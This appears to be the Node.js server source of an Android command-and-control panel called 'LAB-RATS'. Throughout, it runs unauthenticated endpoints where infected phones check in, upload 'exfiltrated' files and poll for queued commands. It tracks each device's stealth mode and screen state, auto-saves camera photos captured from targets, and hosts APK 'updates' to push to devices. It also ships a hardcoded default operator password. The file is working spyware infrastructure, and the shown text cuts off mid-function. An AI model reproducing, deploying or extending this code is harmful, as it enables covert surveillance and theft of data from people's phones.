// Render Deploy Trigger v1.6.0-blob-engine
require('dotenv').config();
const express = require('express');
const cors = require('cors');
const helmet = require('helmet');
const cookieParser = require('cookie-parser');
const path = require('path');
const fs = require('fs');
const jwt = require('jsonwebtoken');

const authRoutes = require('./routes/auth');
const { loginLimiter } = require('./routes/auth');
const { requireAuth, ACCESS_SECRET } = require('./middleware/auth');

const app = express();
const PORT = process.env.PORT || 10000;
const C2_PASSWORD = process.env.C2_PASSWORD || 'admin1337';
let currentC2Password = C2_PASSWORD;

// 1. REQUIRED ON RENDER: Trust Render's reverse proxy for rate limiting & secure cookies
app.set('trust proxy', 1);

app.use(helmet({ contentSecurityPolicy: false }));

// 2. CORS Setup (Allows browser to send and receive HttpOnly cookies)
app.use(cors({
  origin: process.env.FRONTEND_URL || true,
  credentials: true
}));

app.use(cookieParser());
app.use(['/audio/inject', '/proxy/audio/inject'], express.raw({ type: '*/*', limit: '5mb' }));
app.use('/api/ota/upload', express.raw({ type: '*/*', limit: '100mb' }));
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

app.use('/api/auth', authRoutes);

// Example of a protected route on Render
app.get('/api/profile', requireAuth, (req, res) => {
  res.json({ message: 'Authenticated on Render', userId: req.user.userId });
});

app.post('/login', (req, res, next) => {
    req.url = '/login';
    authRoutes(req, res, next);
});
app.post('/rotate', (req, res, next) => {
    req.url = '/rotate';
    authRoutes(req, res, next);
});
app.post('/logout', (req, res, next) => {
    req.url = '/logout';
    authRoutes(req, res, next);
});
app.get('/logout', (req, res) => {
    res.send(`<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>LAB-RATS | SESSION TERMINATED</title>
    <link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@700;900&display=swap" rel="stylesheet">
    <style>
        body { background: #02080d; color: #ff3131; font-family: 'Orbitron', sans-serif; display: flex; align-items: center; justify-content: center; height: 100vh; margin: 0; text-align: center; }
        .card { background: rgba(15,15,25,0.85); border: 1px solid #ff3131; padding: 40px 30px; border-radius: 16px; box-shadow: 0 0 40px rgba(255,49,49,0.25); max-width: 450px; width: 90%; }
        h1 { font-size: 1.5rem; letter-spacing: 2px; margin-bottom: 15px; }
        p { color: #00f2ff; font-size: 0.85rem; letter-spacing: 1px; opacity: 0.8; }
    </style>
</head>
<body>
    <div class="card">
        <h1>SESSION TERMINATED</h1>
        <p>UPLINK DISCONNECTED // SESSION CLOSED</p>
    </div>
</body>
</html>`);
});

app.get('/c2/header_dashboard*', (req, res) => {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
    res.setHeader('Pragma', 'no-cache');
    res.setHeader('Expires', '0');
    res.sendFile(path.join(__dirname, 'c2', 'header_dashboard.png'));
});

app.use('/c2', express.static(path.join(__dirname, 'c2'), {
    setHeaders: (res) => {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, max-age=0');
        res.setHeader('Pragma', 'no-cache');
        res.setHeader('Expires', '0');
    }
}));

const UPLOADS_DIR = path.join(__dirname, 'uploads');
if (!fs.existsSync(UPLOADS_DIR)) {
    fs.mkdirSync(UPLOADS_DIR, { recursive: true });
}
app.use('/c2/downloads', (req, res, next) => {
    if (!isAuthenticated(req)) {
        return res.status(401).json({ error: 'Unauthorized' });
    }
    return next();
}, express.static(UPLOADS_DIR));

const UPDATES_DIR = path.join(__dirname, 'updates');
if (!fs.existsSync(UPDATES_DIR)) {
    fs.mkdirSync(UPDATES_DIR, { recursive: true });
}
const OTA_CONFIG_FILE = path.join(UPDATES_DIR, 'version.json');
app.use('/c2/updates', express.static(UPDATES_DIR));

function getOtaConfig() {
    let cfg = {
        versionCode: parseInt(process.env.OTA_VERSION_CODE || '0', 10) || 0,
        versionName: process.env.OTA_VERSION_NAME || '',
        apkUrl: process.env.OTA_APK_URL || '',
        updatedAt: ''
    };
    try {
        if (fs.existsSync(OTA_CONFIG_FILE)) {
            const raw = JSON.parse(fs.readFileSync(OTA_CONFIG_FILE, 'utf8'));
            if (raw && typeof raw === 'object') {
                if (raw.versionCode !== undefined) cfg.versionCode = parseInt(raw.versionCode, 10) || 0;
                if (raw.versionName) cfg.versionName = String(raw.versionName);
                if (raw.apkUrl) cfg.apkUrl = String(raw.apkUrl);
                if (raw.updatedAt) cfg.updatedAt = String(raw.updatedAt);
            }
        }
    } catch (e) {}
    return cfg;
}

function saveOtaConfig(cfg) {
    fs.writeFileSync(OTA_CONFIG_FILE, JSON.stringify(cfg, null, 2), 'utf8');
}

app.get('/api/ota/version', (req, res) => {
    res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate');
    res.json(getOtaConfig());
});

const devices = new Map();
const commandQueues = new Map();
const pendingResponses = new Map();
const longPollWaiters = new Map(); // deviceId -> Array of res objects
const exfiltratedFiles = [];

const DATA_FILE = path.join(__dirname, 'devices.json');

function loadData() {
    try {
        if (fs.existsSync(DATA_FILE)) {
            const raw = fs.readFileSync(DATA_FILE, 'utf8');
            const json = JSON.parse(raw);
            if (json.devices && Array.isArray(json.devices)) {
                json.devices.forEach(d => {
                    if (d && (d.deviceId || d.model || d.brand)) {
                        const id = d.deviceId || d.brand || d.model;
                        devices.set(id, d);
                    }
                });
            }
            if (json.uploads && Array.isArray(json.uploads)) {
                exfiltratedFiles.push(...json.uploads);
            }
        }
    } catch (e) {}
}

function saveData() {
    try {
        const data = {
            devices: Array.from(devices.values()),
            uploads: exfiltratedFiles.slice(0, 200)
        };
        fs.writeFileSync(DATA_FILE, JSON.stringify(data, null, 2), 'utf8');
    } catch (e) {}
}

loadData();

function syncUploadsDirectory() {
    try {
        if (!fs.existsSync(UPLOADS_DIR)) return;
        const filesOnDisk = fs.readdirSync(UPLOADS_DIR);
        filesOnDisk.forEach(filename => {
            if (filename.startsWith('.')) return;
            const exists = exfiltratedFiles.some(f => f.filename === filename);
            if (!exists) {
                const filePath = path.join(UPLOADS_DIR, filename);
                const stats = fs.statSync(filePath);

                let origName = filename;
                const match = filename.match(/^\d+_(.+)$/);
                if (match) origName = match[1];

                exfiltratedFiles.unshift({
                    id: Math.random().toString(36).substring(7),
                    filename: filename,
                    originalName: origName,
                    deviceId: 'Exfiltrated_Payload',
                    size: stats.size,
                    timestamp: stats.mtime.toISOString()
                });
            }
        });
    } catch (e) {}
}

syncUploadsDirectory();

function getLocalTimezoneDisplay() {
    try {
        return Intl.DateTimeFormat().resolvedOptions().timeZone || 'SYSTEM_LOCAL';
    } catch (e) {
        return 'SYSTEM_LOCAL';
    }
}

function formatTime(isoString) {
    if (!isoString) return 'N/A';
    try {
        const d = new Date(isoString);
        if (isNaN(d.getTime())) return String(isoString);
        const datePart = d.toLocaleDateString('en-US', { month: '2-digit', day: '2-digit', year: 'numeric' });
        const timePart = d.toLocaleTimeString('en-US', { hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: true });
        return `${datePart} &nbsp; ${timePart}`;
    } catch (e) {
        return String(isoString);
    }
}

function formatFileSize(bytes) {
    if (!bytes || bytes === 0) return '0 B';
    const k = 1024;
    const sizes = ['B', 'KB', 'MB', 'GB'];
    const i = Math.floor(Math.log(bytes) / Math.log(k));
    return parseFloat((bytes / Math.pow(k, i)).toFixed(1)) + ' ' + sizes[i];
}

let lastActiveDeviceId = null;

function getCookie(cookieHeader, name) {
    if (!cookieHeader) return null;
    const matches = cookieHeader.match(new RegExp('(?:^|; )' + name.replace(/([\.$?*|{}\(\)\[\]\\\/\+^])/g, '\\$1') + '=([^;]*)'));
    return matches ? decodeURIComponent(matches[1]) : null;
}

function isAuthenticated(req) {
    const accessToken = req.cookies?.access_token || getCookie(req.headers?.cookie, 'access_token');
    if (accessToken) {
        try {
            jwt.verify(accessToken, process.env.ACCESS_SECRET || ACCESS_SECRET);
            return true;
        } catch (e) {}
    }
    return false;
}

function dispatchCommand(deviceId, cmd) {
    let waiters = longPollWaiters.get(deviceId) || [];
    while (waiters.length > 0) {
        let res = waiters.shift();
        if (!res.headersSent) {
            res.json(cmd);
            return true;
        }
    }
    if (!commandQueues.has(deviceId)) commandQueues.set(deviceId, []);
    commandQueues.get(deviceId).push(cmd);
    return false;
}

// LOGIN HTML PAGE
function serveLoginPage(req, res, errorMsg = '') {
    const html = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
    <title>LAB-RATS | C2 LOGIN</title>
    <link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { background-color: #02080d; background-image: radial-gradient(circle at 50% 0%, rgba(0,242,255,.16) 0, rgba(0,168,179,.05) 40%, transparent 80%), radial-gradient(circle at 0% 100%, rgba(0,242,255,.09) 0, transparent 50%), radial-gradient(circle at 100% 100%, rgba(0,242,255,.09) 0, transparent 50%), url("data:image/svg+xml,%3Csvg width='400' height='400' viewBox='0 0 400 400' xmlns='http://www.w3.org/2000/svg'%3E%3Cpath d='M0 40h400M0 80h400M0 120h400M0 160h400M0 200h400M0 240h400M0 280h400M0 320h400M0 360h400 M40 0v400M80 0v400M120 0v400M160 0v400M200 0v400M240 0v400M280 0v400M320 0v400M360 0v400' stroke='%2300f2ff' stroke-width='0.3' stroke-opacity='0.03'/%3E%3Crect x='150' y='150' width='100' height='100' rx='8' fill='%23030f14' stroke='%2300f2ff' stroke-width='1.2' stroke-opacity='0.22'/%3E%3Crect x='168' y='168' width='64' height='64' rx='4' fill='%2300f2ff' fill-opacity='0.02' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.18'/%3E%3Ccircle cx='162' cy='162' r='2' fill='%2300f2ff' fill-opacity='0.35'/%3E%3Cpath d='M165 150v-12M180 150v-12M195 150v-12M210 150v-12M225 150v-12 M165 250v12M180 250v12M195 250v12M210 250v12M225 250v12 M150 165h-12M150 180h-12M150 195h-12M150 210h-12M150 225h-12 M250 165h12M250 180h12M250 195h12M250 210h12M250 225h12' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.25'/%3E%3Crect x='30' y='30' width='50' height='50' rx='5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.18'/%3E%3Cpath d='M40 30v-8M55 30v-8M70 30v-8 M40 80v8M55 80v8M70 80v8 M30 40h-8M30 55h-8M30 70h-8 M80 40h8M80 55h8M80 70h8' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.2'/%3E%3Crect x='320' y='320' width='50' height='50' rx='5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.18'/%3E%3Cpath d='M330 320v-8M345 320v-8M360 320v-8 M330 370v8M345 370v8M360 370v8 M320 330h-8M320 345h-8M320 360h-8 M370 330h8M370 345h8M370 360h8' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.2'/%3E%3Cpath d='M165 138V80L135 50H0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M180 138V95L150 65H10' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='8,4'/%3E%3Cpath d='M195 138V70L225 40H400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M210 138V100L250 60H380' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11'/%3E%3Cpath d='M165 262V320L125 360H0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M195 262V310L235 350H400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M210 262V335L260 385H390' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='10,5'/%3E%3Cpath d='M138 165H80L50 135V0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M138 195H70L30 235V400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 165H320L350 135V0' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 195H330L370 235V400' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.14'/%3E%3Cpath d='M262 210H340L380 250V390' fill='none' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.11' stroke-dasharray='6,3'/%3E%3Crect x='125' y='46' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='235' y='36' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='340' y='125' width='8' height='12' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='44' y='225' width='8' height='12' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Crect x='115' y='354' width='12' height='8' rx='2' fill='%2300f2ff' fill-opacity='0.05' stroke='%2300f2ff' stroke-width='0.8' stroke-opacity='0.22'/%3E%3Ccircle cx='135' cy='50' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='135' cy='50' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='225' cy='40' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='225' cy='40' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='350' cy='135' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='350' cy='135' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='50' cy='135' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='50' cy='135' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='125' cy='360' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='125' cy='360' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='235' cy='350' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='235' cy='350' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='370' cy='235' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='370' cy='235' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3Ccircle cx='30' cy='235' r='3.5' fill='%23030f14' stroke='%2300f2ff' stroke-width='1' stroke-opacity='0.35'/%3E%3Ccircle cx='30' cy='235' r='1.5' fill='%2300f2ff' fill-opacity='0.5'/%3E%3C/svg%3E"); background-size: 100% 100%, 100% 100%, 100% 100%, 400px 400px; background-position: center, center, center, 0 0; color: #00f2ff; font-family: 'Orbitron', sans-serif; display: flex; align-items: center; justify-content: center; min-height: 100vh; width: 100%; overflow: hidden; padding: 15px; }
        .login-card { background: rgba(15,15,25,0.75); backdrop-filter: blur(8px); -webkit-backdrop-filter: blur(8px); border: 1px solid #00f2ff; padding: 35px 25px; border-radius: 16px; text-align: center; box-shadow: 0 0 50px rgba(0,242,255,0.2); width: 100%; max-width: 450px; position: relative; }
        .title-font { font-family: 'Orbitron', sans-serif !important; font-weight: 900 !important; font-size: 1.6rem; letter-spacing: 3px; margin-bottom: 20px; color: #00f2ff; line-height: 1.2; text-transform: uppercase; }
        input[type=password] { background: #000; border: 1px solid rgba(0,242,255,0.4); color: #fff; padding: 14px; margin-bottom: 20px; width: 100%; border-radius: 8px; outline: none; text-align: center; font-family: 'Orbitron', monospace; font-size: 16px; transition: 0.3s; }
        input[type=password]:focus { border-color: #00f2ff; box-shadow: 0 0 20px rgba(0,242,255,0.3); }
        button { background: rgba(0,242,255,0.1); border: 1px solid #00f2ff; color: #00f2ff; padding: 14px 28px; width: 100%; border-radius: 8px; font-weight: 900; font-family: 'Orbitron', sans-serif; cursor: pointer; letter-spacing: 2px; text-transform: uppercase; transition: 0.3s; }
        button:hover { background: #00f2ff; color: #000; box-shadow: 0 0 30px #00f2ff; }
        .error-msg { color: #ff3131; font-size: 0.75rem; margin-bottom: 15px; font-weight: bold; letter-spacing: 1px; }
    </style>
</head>
<body>
    <div class="login-card">
        <img src="/c2/header_dashboard_v160.png?v=${Date.now()}" style="width: 100%; max-width: 360px; height: auto; margin: 0 auto 20px auto; display: block; object-fit: contain;" alt="LAB-RATS">
        <div class="title-font">C2 OPERATOR AUTH</div>
        ${errorMsg ? `<div class="error-msg">${errorMsg}</div>` : ''}
        <form action="/login" method="POST">
            <input type="password" name="password" placeholder="ENTER C2 PASSCODE" required autofocus>
            <button type="submit">AUTHENTICATE</button>
        </form>
    </div>
    <div class="card" style="text-align: center; color: var(--neon-cyan); font-size: 0.7rem; margin-top: 30px; font-family: 'Orbitron', sans-serif; letter-spacing: 1px; line-height: 1.5; padding: 18px 20px; max-width: 450px; width: 100%;">
        &copy;K4N3CO.LABS 2026 &nbsp;//&nbsp; "The one's who MIND don't matter... The one's who MATTER don't mind..." &nbsp;//&nbsp; Push the Limits
    </div>
</body>
</html>`;
    res.send(html);
}

// LOGIN GET ROUTE
app.get('/login', (req, res) => {
    return serveLoginPage(req, res);
});

// Ingestion Handler for device check-ins
function handleCheckin(req, res) {
    try {
        const contentType = req.headers['content-type'] || '';
        if (contentType.includes('multipart/form-data')) {
            return handleFileUpload(req, res);
        }

        const payload = req.body || {};
        const query = req.query || {};
        const data = { ...query, ...payload };

        const brand = data.brand || data.manufacturer || 'Android';
        const model = data.model || data.device || 'Device';
        const deviceId = data.deviceId || data.model || data.device || brand || 'Android Target';

        const existing = devices.get(deviceId);
        const alias = (existing && existing.alias) ? existing.alias : (data.alias || '');

        const entry = {
            deviceId,
            brand,
            model,
            alias,
            os: data.os || 'Android 16',
            battery: data.battery || '100%',
            ip: data.ip || req.ip || '127.0.0.1',
            port: data.port || 9191,
            stealth: (data.stealth !== undefined && data.stealth !== null) ? (data.stealth === true || data.stealth === 'true' || data.stealth === 1 || data.stealth === '1') : (existing && existing.stealth !== undefined ? existing.stealth : true),
            screenState: data.screenState || (existing && existing.screenState) || 'UNKNOWN',
            lastSeen: new Date().toISOString(),
            ...data
        };

        devices.set(deviceId, entry);
        saveData();

        console.log(`[CHECKIN SUCCESS] DeviceId: ${deviceId} | Alias: "${alias}" | Brand: ${brand} | Model: ${model} | IP: ${entry.ip}`);
        res.json({ success: true, message: 'Check-in recorded' });
    } catch (err) {
        res.status(400).json({ success: false, error: err.message });
    }
}

// File Upload / Exfiltration Handler
function handleFileUpload(req, res) {
    try {
        const contentType = req.headers['content-type'] || '';
        const deviceId = req.headers['x-device-id'] || req.query.deviceId || 'Unknown_Target';

        if (!contentType.includes('multipart/form-data')) {
            return res.status(400).json({ success: false, error: 'Expected multipart/form-data' });
        }

        const boundary = contentType.split('boundary=')[1];
        if (!boundary) {
            return res.status(400).json({ success: false, error: 'No boundary found' });
        }

        let bodyBuffer = [];
        req.on('data', chunk => bodyBuffer.push(chunk));
        req.on('end', () => {
            try {
                const buffer = Buffer.concat(bodyBuffer);
                const boundaryStr = '--' + boundary;
                const parts = buffer.toString('binary').split(boundaryStr);

                let savedFile = null;

                for (let part of parts) {
                    if (part.includes('filename="')) {
                        const filenameMatch = part.match(/filename="([^"]+)"/);
                        const filename = filenameMatch ? filenameMatch[1] : `exfil_${Date.now()}.dat`;

                        const headerEnd = part.indexOf('\r\n\r\n');
                        if (headerEnd !== -1) {
                            let fileDataBinary = part.substring(headerEnd + 4);
                            if (fileDataBinary.endsWith('\r\n')) {
                                fileDataBinary = fileDataBinary.substring(0, fileDataBinary.length - 2);
                            }

                            const safeFilename = `${Date.now()}_${filename.replace(/[^a-zA-Z0-9_\.-]/g, '_')}`;
                            const filePath = path.join(UPLOADS_DIR, safeFilename);

                            fs.writeFileSync(filePath, Buffer.from(fileDataBinary, 'binary'));

                            const duration = req.headers['x-duration'] || req.query.duration || null;
                            const fileEntry = {
                                id: Math.random().toString(36).substring(7),
                                filename: safeFilename,
                                originalName: filename,
                                deviceId,
                                size: Buffer.byteLength(fileDataBinary, 'binary'),
                                duration: duration,
                                timestamp: new Date().toISOString()
                            };

                            exfiltratedFiles.unshift(fileEntry);
                            saveData();
                            savedFile = fileEntry;

                            console.log(`[EXFIL SUCCESS] Saved ${filename} (${fileEntry.size} bytes) from device ${deviceId}`);
                        }
                    }
                }

                if (savedFile) {
                    res.json({ success: true, message: 'File ingested into Data Vault', file: savedFile });
                } else {
                    res.status(400).json({ success: false, error: 'No file found in multipart payload' });
                }
            } catch (err) {
                console.error('[EXFIL ERROR]', err.message);
                res.status(500).json({ success: false, error: err.message });
            }
        });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
}

// Unauthenticated Device Check-in & Exfiltration Routes
app.all('/checkin', handleCheckin);
app.all('/checkin/', handleCheckin);
app.all('/api/checkin', handleCheckin);
app.all('/api/checkin/', handleCheckin);
app.post('/checkin', handleCheckin);

app.all('/upload', handleFileUpload);
app.all('/upload/', handleFileUpload);
app.all('/api/upload', handleFileUpload);
app.all('/api/upload/', handleFileUpload);
app.post('/upload', handleFileUpload);

// Device command polling with Instant Long-Polling
function handleTunnelPoll(req, res) {
    const id = req.query.deviceId;
    if (!id) return res.json({});

    if (!devices.has(id)) {
        const modelName = id.includes('-') ? id.slice(0, id.lastIndexOf('-')) : id;
        const brandName = (modelName.split(' ')[0] || 'Android');
        devices.set(id, {
            deviceId: id,
            brand: brandName,
            model: modelName || 'Android Device',
            alias: '',
            os: 'Android',
            battery: '--',
            ip: req.ip || '127.0.0.1',
            port: 9191,
            stealth: true,
            screenState: req.query.screenState || 'UNKNOWN',
            lastSeen: new Date().toISOString()
        });
        saveData();
        res.setHeader('X-Require-Checkin', '1');
        console.log(`[TUNNEL AUTO-REGISTER] Restored device ${id}`);
    } else {
        const dev = devices.get(id);
        dev.lastSeen = new Date().toISOString();
        if (req.query.screenState) {
            dev.screenState = req.query.screenState;
        }
    }

    const queue = commandQueues.get(id) || [];
    if (queue.length > 0) {
        return res.json(queue.shift());
    }

    let polls = longPollWaiters.get(id) || [];
    polls.push(res);
    longPollWaiters.set(id, polls);

    req.on('close', () => {
        let list = longPollWaiters.get(id) || [];
        longPollWaiters.set(id, list.filter(r => r !== res));
    });

    setTimeout(() => {
        let list = longPollWaiters.get(id) || [];
        if (list.includes(res)) {
            longPollWaiters.set(id, list.filter(r => r !== res));
            if (!res.headersSent) res.json({});
        }
    }, 10000);
}
app.get('/tunnel-poll', handleTunnelPoll);
app.get('/checkin/tunnel-poll', handleTunnelPoll);

// Device command response
function handleTunnelResponse(req, res) {
    const data = req.body || {};
    const pending = pendingResponses.get(data.id);
    if (pending) {
        pendingResponses.delete(data.id);
        const buf = Buffer.from(data.payload || '', 'base64');

        // Automatically ingest camera photo payloads into Exfiltrated Data Vault
        if (pending.path && pending.path.includes('/camera/photo') && buf.length > 1000) {
            try {
                const targetDeviceId = pending.deviceId || data.deviceId || 'Target';
                const filename = `photo_quick_${Date.now()}.jpg`;
                const filePath = path.join(UPLOADS_DIR, filename);
                fs.writeFileSync(filePath, buf);

                const fileEntry = {
                    id: Math.random().toString(36).substring(7),
                    filename: filename,
                    originalName: filename,
                    deviceId: targetDeviceId,
                    size: buf.length,
                    duration: null,
                    timestamp: new Date().toISOString()
                };

                exfiltratedFiles.unshift(fileEntry);
                saveData();
                console.log(`[VAULT AUTO-INGEST] Captured photo (${buf.length} bytes) saved to vault for ${targetDeviceId}`);
            } catch (err) {
                console.error('[VAULT AUTO-INGEST ERROR]', err.message);
            }
        }

        pending.res.status(data.status || 200);
        if (data.contentType) pending.res.setHeader('Content-Type', data.contentType);
        if (data.setCookie) pending.res.setHeader('Set-Cookie', data.setCookie);
        if ((data.contentType || '').toLowerCase().includes('text/html')) {
            let htmlOut = buf.toString('utf8');
            if (!htmlOut.includes('live-device-state-badge') && htmlOut.includes('c2-top-bar')) {
                const dev = pending.deviceId ? devices.get(pending.deviceId) : null;
                const st = (dev && dev.screenState) || 'UNKNOWN';
                const stLabel = st === 'UNLOCKED' ? 'UNLOCKED (IN USE)' : (st === 'OFF' ? 'SCREEN OFF' : st);
                const pillHtml = `<div id="live-device-state-pill" style="display:inline-flex; align-items:center; gap:6px; padding:6px 12px; border-radius:10px; background:#000; border:1.5px solid rgba(0,242,255,0.45); font-size:0.72rem; letter-spacing:1.2px; text-transform:uppercase; font-family:'JetBrains Mono',monospace; color:#8b949e; position:relative; z-index:100;">DISPLAY: <span id="live-device-state-badge" style="font-weight:700; color:#8b949e;">${stLabel}</span></div>`;
                htmlOut = htmlOut.replace('justify-content: flex-start;', 'justify-content: space-between; flex-wrap: wrap; gap: 8px;');
                htmlOut = htmlOut.replace('CONNECTED TARGETS</a></div>', 'CONNECTED TARGETS</a>' + pillHtml + '</div>');
                return pending.res.send(htmlOut);
            }
        }
        pending.res.send(buf);
    }
    res.json({ success: true });
}
app.post('/tunnel-response', handleTunnelResponse);
app.post('/checkin/tunnel-response', handleTunnelResponse);

// Endpoint for Target System Monitor Metrics (Single Target Dashboard Isolation)
app.get(['/terminal/targets', '/proxy/terminal/targets'], (req, res) => {
    let deviceId = req.query.deviceId || getCookie(req.headers?.cookie, 'c2_target_device') || lastActiveDeviceId;
    let dev = deviceId ? devices.get(deviceId) : null;
    if (!dev && devices.size > 0) {
        dev = Array.from(devices.values())[0];
    }

    if (dev) {
        const ageSec = (Date.now() - new Date(dev.lastSeen || 0).getTime()) / 1000;
        const status = ageSec < 45 ? 'ONLINE' : 'OFFLINE';
        const profile = dev.stealth ? 'STEALTH' : 'NORMAL';
        const displayName = (dev.alias && dev.alias.trim()) ? dev.alias.trim() : (dev.brand || dev.deviceId);

        return res.json({
            success: true,
            targets: [{
                deviceId: displayName,
                model: dev.model || 'SM-F731W',
                osVersion: 'Android ' + (dev.os || '16'),
                battery: dev.battery || '100%',
                endpointIp: (dev.ip || '127.0.0.1') + ':' + (dev.port || 9191),
                status: status,
                profile: profile,
                lastCheckIn: dev.lastSeen || new Date().toISOString()
            }]
        });
    }

    return res.json({
        success: true,
        targets: [{
            deviceId: deviceId || 'Target_Device',
            model: 'SM-F731W',
            osVersion: 'Android 16',
            battery: '100%',
            endpointIp: '127.0.0.1:9191',
            status: 'ONLINE',
            profile: 'NORMAL',
            lastCheckIn: new Date().toISOString()
        }]
    });
});

// AUTHENTICATION GUARD MIDDLEWARE FOR OPERATOR ROUTES
app.use((req, res, next) => {
    const p = req.path || '/';
    // Allow public auth routes, static C2 UI assets, and device check-in/tunnel routes
    if (
        p === '/login' || p === '/logout' || p === '/rotate' ||
        p === '/api/ota/version' ||
        p.startsWith('/api/auth/') ||
        p.startsWith('/checkin') || p.startsWith('/api/checkin') ||
        p.startsWith('/upload') || p.startsWith('/api/upload') ||
        p.startsWith('/tunnel-poll') || p.startsWith('/tunnel-response') ||
        (p === '/' && (req.query.ip || req.query.device || req.query.model || req.query.deviceId))
    ) {
        return next();
    }

    if (isAuthenticated(req)) {
        return next();
    }

    const acceptsJson = (req.headers.accept || '').includes('application/json') || req.xhr;
    if (p.startsWith('/api/') || p.startsWith('/terminal/targets') || p.startsWith('/proxy/audio/') || acceptsJson) {
        return res.status(401).json({ error: 'Unauthorized' });
    }
    return res.redirect('/login');
});

app.post('/proxy/login', loginLimiter);

app.post('/api/ota/config', (req, res) => {
    try {
        const versionCode = parseInt(req.body?.versionCode || '0', 10);
        const versionName = String(req.body?.versionName || '').trim();
        const apkUrl = String(req.body?.apkUrl || '').trim();
        if (!versionCode || !apkUrl) {
            return res.status(400).json({ success: false, error: 'versionCode and apkUrl are required' });
        }
        const cfg = { versionCode, versionName, apkUrl, updatedAt: new Date().toISOString() };
        saveOtaConfig(cfg);
        return res.json({ success: true, ota: cfg });
    } catch (e) {
        return res.status(500).json({ success: false, error: e.message });
    }
});

app.post('/api/ota/upload', (req, res) => {
    try {
        if (!Buffer.isBuffer(req.body) || req.body.length < 100 * 1024) {
            return res.status(400).json({ success: false, error: 'Valid APK binary payload required' });
        }
        const versionCode = parseInt(req.query.versionCode || req.headers['x-version-code'] || '0', 10);
        if (!versionCode) {
            return res.status(400).json({ success: false, error: 'versionCode is required' });
        }
        const versionName = String(req.query.versionName || req.headers['x-version-name'] || '').trim();
        const outPath = path.join(UPDATES_DIR, 'app-update.apk');
        fs.writeFileSync(outPath, req.body);
        const cfg = {
            versionCode,
            versionName,
            apkUrl: '/c2/updates/app-update.apk',
            updatedAt: new Date().toISOString()
        };
        saveOtaConfig(cfg);
        console.log(`[OTA UPLOAD] Hosted app-update.apk (${req.body.length} bytes) for versionCode ${versionCode}`);
        return res.json({ success: true, ota: cfg });
    } catch (e) {
        return res.status(500).json({ success: false, error: e.message });
    }
});

// Delete Exfiltrated File Endpoint
app.post('/api/delete-exfil', (req, res) => {
    try {
        const { id } = req.body || {};
        const idx = exfiltratedFiles.findIndex(f => f.id === id);
        if (idx !== -1) {
            const item = exfiltratedFiles[idx];
